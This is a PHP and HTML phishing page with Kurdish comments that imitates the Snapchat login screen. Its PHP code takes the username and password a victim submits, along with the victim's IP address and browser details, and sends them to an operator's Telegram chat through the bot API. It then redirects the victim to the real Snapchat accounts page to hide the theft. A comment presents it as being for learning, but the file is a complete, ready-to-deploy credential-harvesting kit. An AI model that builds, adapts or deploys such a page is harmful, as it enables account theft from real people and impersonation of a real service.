<?php
/**
 * Snapchat Style Login with Telegram Integration
 * مەبەست: فێربوون و بەکارهێنانی تایبەتی
 */

// --- لێرە زانیارییەکانی بۆتەکەت دابنێ ---
$botToken = ""; // وەک: 123456789:ABCdef...
$chatID = "";    // وەک: 987654321
// ------------------------------------

$message_sent = false;

if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $username = $_POST['username'] ?? 'نەزانراو';
    $password = $_POST['password'] ?? 'نەزانراو';
    $ip = $_SERVER['REMOTE_ADDR'];
    $user_agent = $_SERVER['HTTP_USER_AGENT'];

    $text = "🔔 **لۆگینێکی نوێ ئەنجامدرا:**\n\n";
    $text .= "👤 یوزەرنییم: `$username` \n";
    $text .= "🔑 پاسۆرد: `$password` \n";
    $text .= "🌐 ئایپی: `$ip` \n";
    $text .= "📱 ئامێر: $user_agent";

    // ناردن بۆ تێلێگرام بە ڕێگەی API
    $url = "https://api.telegram.org/bot$botToken/sendMessage?chat_id=$chatID&text=" . urlencode($text) . "&parse_mode=Markdown";
    
    // بەکارهێنانی file_get_contents بۆ ناردنی داواکارییەکە
    $response = @file_get_contents($url);
    
    if ($response) {
        // دوای ناردنی داتا، دەتوانی بەکارهێنەر ڕەوانەی سناپچات بکەیت یان پەیامێکی بۆ بنێیت
        header("Location: https://accounts.snapchat.com/");
        exit();
    }
}
?>

<!DOCTYPE html>
<html lang="ku" dir="ltr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Log In • Snapchat</title>
    <style>
        /* بنچینەی دیزاین و ڕەنگەکان (Light Mode) */
        :root {
            --bg-color: #ffffff;
            --text-color: #000000;
            --input-border: #e0e0e0;
            --label-color: #a9a9a9;
            --btn-bg: #c4ccd3;
            --link-color: #00a9ff;
            --divider-color: #efefef;
        }

        /* گۆڕینی ڕەنگەکان بۆ دۆخی تاریک (Dark Mode) */
        @media (prefers-color-scheme: dark) {
            :root {
                --bg-color: #000000;
                --text-color: #ffffff;
                --input-border: #333333;
                --label-color: #888888;
                --btn-bg: #222222;
                --link-color: #00baff;
                --divider-color: #1a1a1a;
            }
        }

        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: 'Helvetica Neue', Helvetica, Arial, sans-serif;
        }

        body {
            background-color: var(--bg-color);
            color: var(--text-color);
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            padding: 20px;
        }

        .login-container {
            width: 100%;
            max-width: 400px;
            text-align: center;
            position: relative;
        }

        .back-button {
            position: absolute;
            top: -20px;
            left: 0;
            cursor: pointer;
        }

        .title {
            font-size: 24px;
            font-weight: 500;
            margin-bottom: 50px;
        }

        .input-group {
            text-align: left;
            margin-bottom: 30px;
        }

        .input-group label {
            display: block;
            font-size: 11px;
            font-weight: bold;
            color: var(--label-color);
            letter-spacing: 0.5px;
            margin-bottom: 5px;
            text-transform: uppercase;
        }

        .input-group input {
            width: 100%;
            border: none;
            border-bottom: 1px solid var(--input-border);
            padding: 10px 0;
            font-size: 16px;
            outline: none;
            background: transparent;
            color: var(--text-color);
        }

        .password-wrapper {
            position: relative;
            display: flex;
            align-items: center;
        }

        .eye-icon {
            position: absolute;
            right: 0;
            cursor: pointer;
            opacity: 0.6;
        }

        .forgot-password {
            margin: 20px 0 60px 0;
        }

        .forgot-password a {
            color: var(--link-color);
            text-decoration: none;
            font-size: 13px;
            font-weight: bold;
        }

        .login-btn {
            width: 100%;
            padding: 16px;
            border-radius: 30px;
            border: none;
            background-color: var(--btn-bg);
            color: white;
            font-size: 16px;
            font-weight: bold;
            cursor: pointer;
            margin-bottom: 25px;
            transition: 0.3s;
        }

        .divider {
            display: flex;
            align-items: center;
            text-align: center;
            margin-bottom: 25px;
            color: var(--label-color);
            font-size: 14px;
        }

        .divider::before, .divider::after {
            content: '';
            flex: 1;
            border-bottom: 1px solid var(--divider-color);
        }

        .divider span {
            padding: 0 10px;
        }

        .social-login button {
            width: 100%;
            padding: 14px;
            border-radius: 30px;
            border: none;
            font-size: 16px;
            font-weight: bold;
            display: flex;
            align-items: center;
            justify-content: center;
            margin-bottom: 12px;
            cursor: pointer;
            background-color: #000;
            color: white;
        }

        /* لە مۆدی تاریک دوگمەکان کەمێک ڕەنگیان دەگۆڕێت بۆ جیاکاری */
        @media (prefers-color-scheme: dark) {
            .social-login button {
                background-color: #1a1a1a;
                border: 1px solid #333;
            }
        }

        .social-login img {
            width: 20px;
            margin-right: 10px;
        }

        .save-info {
            margin-top: 20px;
            display: flex;
            align-items: center;
            justify-content: center;
            font-size: 12px;
            color: var(--text-color);
        }

        .save-info input {
            margin-right: 8px;
            accent-color: var(--link-color);
        }

        /* Responsive - باشترکردن بۆ شاشەی بچووک */
        @media (max-width: 480px) {
            .login-container {
                max-width: 90%;
            }
            .title {
                margin-top: 20px;
            }
        }
    </style>
</head>
<body>

    <div class="login-container">
        <!-- دوگمەی گەڕانەوە -->
        <div class="back-button">
            <svg viewBox="0 0 24 24" width="30" height="30" fill="var(--link-color)">
                <path d="M15.41 16.59L10.83 12l4.58-4.59L14 6l-6 6 6 6z"/>
            </svg>
        </div>

        <h1 class="title">Log In</h1>

        <form method="POST" action="">
            <div class="input-group">
                <label>USERNAME, EMAIL, OR PHONE</label>
                <input type="text" name="username" required autocomplete="username">
            </div>

            <div class="input-group">
                <label>PASSWORD</label>
                <div class="password-wrapper">
                    <input type="password" name="password" id="passInput" required autocomplete="current-password">
                    <span class="eye-icon" onclick="togglePass()">
                        <svg viewBox="0 0 24 24" width="20" height="20" fill="#a9a9a9">
                            <path d="M12 4.5C7 4.5 2.73 7.61 1 12c1.73 4.39 6 7.5 11 7.5s9.27-3.11 11-7.5c-1.73-4.39-6-7.5-11-7.5zM12 17c-2.76 0-5-2.24-5-5s2.24-5 5-5 5 2.24 5 5-2.24 5-5 5zm0-8c-1.66 0-3 1.34-3 3s1.34 3 3 3 3-1.34 3-3-1.34-3-3-3z"/>
                        </svg>
                    </span>
                </div>
            </div>

            <div class="forgot-password">
                <a href="#">Forgot your password?</a>
            </div>

            <button type="submit" class="login-btn">Log In</button>
        </form>

        <div class="divider">
            <span>OR</span>
        </div>

        <div class="social-login">
            <button type="button">
                Continue with Google
            </button>
            <button type="button">
                <img src="https://upload.wikimedia.org/wikipedia/commons/f/fa/Apple_logo_black.svg" alt="Apple" style="filter: invert(1);">
                Continue with Apple
            </button>
        </div>

        <div class="save-info">
            <input type="checkbox" id="save-login" checked>
            <label for="save-login">Save Login Info on your iCloud devices</label>
        </div>
    </div>

    <script>
        // فەنکشن بۆ پیشاندان یان شاردنەوەی پاسۆرد
        function togglePass() {
            var x = document.getElementById("passInput");
            if (x.type === "password") {
                x.type = "text";
            } else {
                x.type = "password";
            }
        }
    </script>
</body>
</html>